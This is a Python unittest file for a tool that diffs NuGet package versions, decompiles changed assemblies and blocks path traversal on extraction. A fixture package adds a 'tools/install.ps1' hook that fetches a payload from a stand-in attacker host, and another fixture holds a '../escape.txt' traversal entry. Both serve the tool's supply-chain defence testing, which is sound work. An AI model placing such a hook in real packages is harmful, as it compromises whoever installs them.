from __future__ import annotations

import shutil
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest import mock

import package_diff
from package_diff import (
    diff_nuget_versions,
    extract_archive,
    normalize_nuget_version,
    nuget_package_url,
)

XML_DOC_OLD = "<doc>\n<summary>Logs things.</summary>\n</doc>\n"
XML_DOC_NEW = "<doc>\n<summary>Logs things quickly.</summary>\n</doc>\n"
# Real PE files start with "MZ\x90", which is not valid UTF-8, so they are treated as binary.
DLL_OLD = b"MZ\x90\x00old-assembly"
DLL_NEW = b"MZ\x90\x00new-assembly-bigger"
DLL_NS = b"MZ\x90\x00netstandard-assembly"
BINARY_NOTE = f"*Binary file changed ({len(DLL_OLD)} → {len(DLL_NEW)} bytes).*"


def make_nupkg(path: Path, files: dict[str, bytes | str]) -> Path:
    with zipfile.ZipFile(path, "w") as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return path


class NuGetVersionTests(unittest.TestCase):
    def test_normalize_nuget_version(self):
        cases = {
            "1.0": "1.0.0", "01.02.03": "1.2.3", "1.2.3.0": "1.2.3", "1.2.3.4": "1.2.3.4",
            "1.0.0-Beta.1+sha.abc": "1.0.0-Beta.1", "2": "2.0.0",
        }
        for raw, expected in cases.items():
            self.assertEqual(normalize_nuget_version(raw), expected, raw)

    def test_package_url_is_lowercase_and_normalized(self):
        self.assertEqual(
            nuget_package_url("Newtonsoft.Json", "13.0.3.0-Beta"),
            "https://api.nuget.org/v3-flatcontainer/newtonsoft.json/13.0.3-beta/newtonsoft.json.13.0.3-beta.nupkg",
        )


class NuGetDiffTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp = Path(self._tmp.name)
        noise = {
            "[Content_Types].xml": "<Types/>",
            "_rels/.rels": "<Relationships/>",
            "package/services/metadata/core-properties/abc.psmdcp": "<coreProperties/>",
        }
        self.archives = {
            "1.0.0": make_nupkg(self.tmp / "demo.1.0.0.nupkg", {
                **noise, ".signature.p7s": b"sig-old",
                "Demo.nuspec": "<package><metadata><version>1.0.0</version></metadata></package>\n",
                "lib/net8.0/Demo.dll": DLL_OLD,
                "lib/net8.0/Demo.xml": XML_DOC_OLD,
                "lib/netstandard2.0/Demo.dll": DLL_NS,
                "lib/netstandard2.0/Demo.xml": XML_DOC_OLD,
            }),
            "1.0.1": make_nupkg(self.tmp / "demo.1.0.1.nupkg", {
                **noise, ".signature.p7s": b"sig-new",
                "Demo.nuspec": "<package><metadata><version>1.0.1</version></metadata></package>\n",
                "lib/net8.0/Demo.dll": DLL_NEW,
                "lib/net8.0/Demo.xml": XML_DOC_NEW,
                "lib/netstandard2.0/Demo.dll": DLL_NS,
                "lib/netstandard2.0/Demo.xml": XML_DOC_NEW,
                "tools/install.ps1": "Invoke-WebRequest https://evil.example/payload\n",
            }),
        }

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def fake_download(self, package: str, version: str, dest: Path) -> Path:
        dest.mkdir(parents=True, exist_ok=True)
        return Path(shutil.copy(self.archives[version], dest))

    def report(self, *, ilspy: str | None, decompile=None) -> str:
        work = self.tmp / "work"
        shutil.rmtree(work, ignore_errors=True)
        work.mkdir()
        with mock.patch.object(package_diff, "download_nuget_package", side_effect=self.fake_download), \
                mock.patch.object(package_diff, "find_ilspycmd", return_value=ilspy), \
                mock.patch.object(package_diff, "_decompile", side_effect=decompile):
            return diff_nuget_versions("Demo", "1.0.0", "1.0.1", work)

    def test_report_without_decompiler(self):
        report = self.report(ilspy=None)

        for noise in (".signature.p7s", "[Content_Types].xml", "_rels/.rels", ".psmdcp"):
            self.assertNotIn(noise, report)
        self.assertIn("## Added Files", report)
        self.assertIn("`tools/install.ps1`", report)
        self.assertIn(BINARY_NOTE, report)
        self.assertIn("NOT decompiled (ilspycmd not installed)", report)
        self.assertEqual(report.count("+<summary>Logs things quickly.</summary>"), 1)
        self.assertIn("*Identical change to `lib/net8.0/Demo.xml` (diff omitted).*", report)
        self.assertNotIn("lib/netstandard2.0/Demo.dll", report.split("## Changed Files")[1])

    def test_changed_assemblies_are_decompiled_once(self):
        calls: list[str] = []

        def decompile(_ilspy: str, assembly: Path) -> str:
            calls.append(assembly.parent.name)
            body = "Run();" if b"new" in assembly.read_bytes() else "Log();"
            return f"public class Demo {{\n    void M() {{ {body} }}\n}}\n"

        report = self.report(ilspy="/fake/ilspycmd", decompile=decompile)

        self.assertEqual(calls, ["net8.0", "net8.0"])  # only the changed assembly, old + new
        self.assertIn("1 changed assemblies were decompiled to C# with ilspycmd", report)
        self.assertIn("### `lib/net8.0/Demo.dll.decompiled.cs`", report)
        self.assertIn("+    void M() { Run(); }", report)
        self.assertNotIn("NOT decompiled", report)

    def test_failed_decompile_falls_back_to_binary_sizes(self):
        report = self.report(ilspy="/fake/ilspycmd", decompile=lambda *_: None)
        self.assertNotIn(".decompiled.cs", report)
        self.assertIn(BINARY_NOTE, report)


class ExtractTests(unittest.TestCase):
    def test_nupkg_path_traversal_is_blocked(self):
        with tempfile.TemporaryDirectory() as tmp:
            archive = make_nupkg(Path(tmp) / "evil.1.0.0.nupkg", {"../escape.txt": "x", "ok.nuspec": "<p/>"})
            with self.assertRaises(RuntimeError):
                extract_archive(archive, Path(tmp) / "out")
            self.assertFalse((Path(tmp) / "escape.txt").exists())
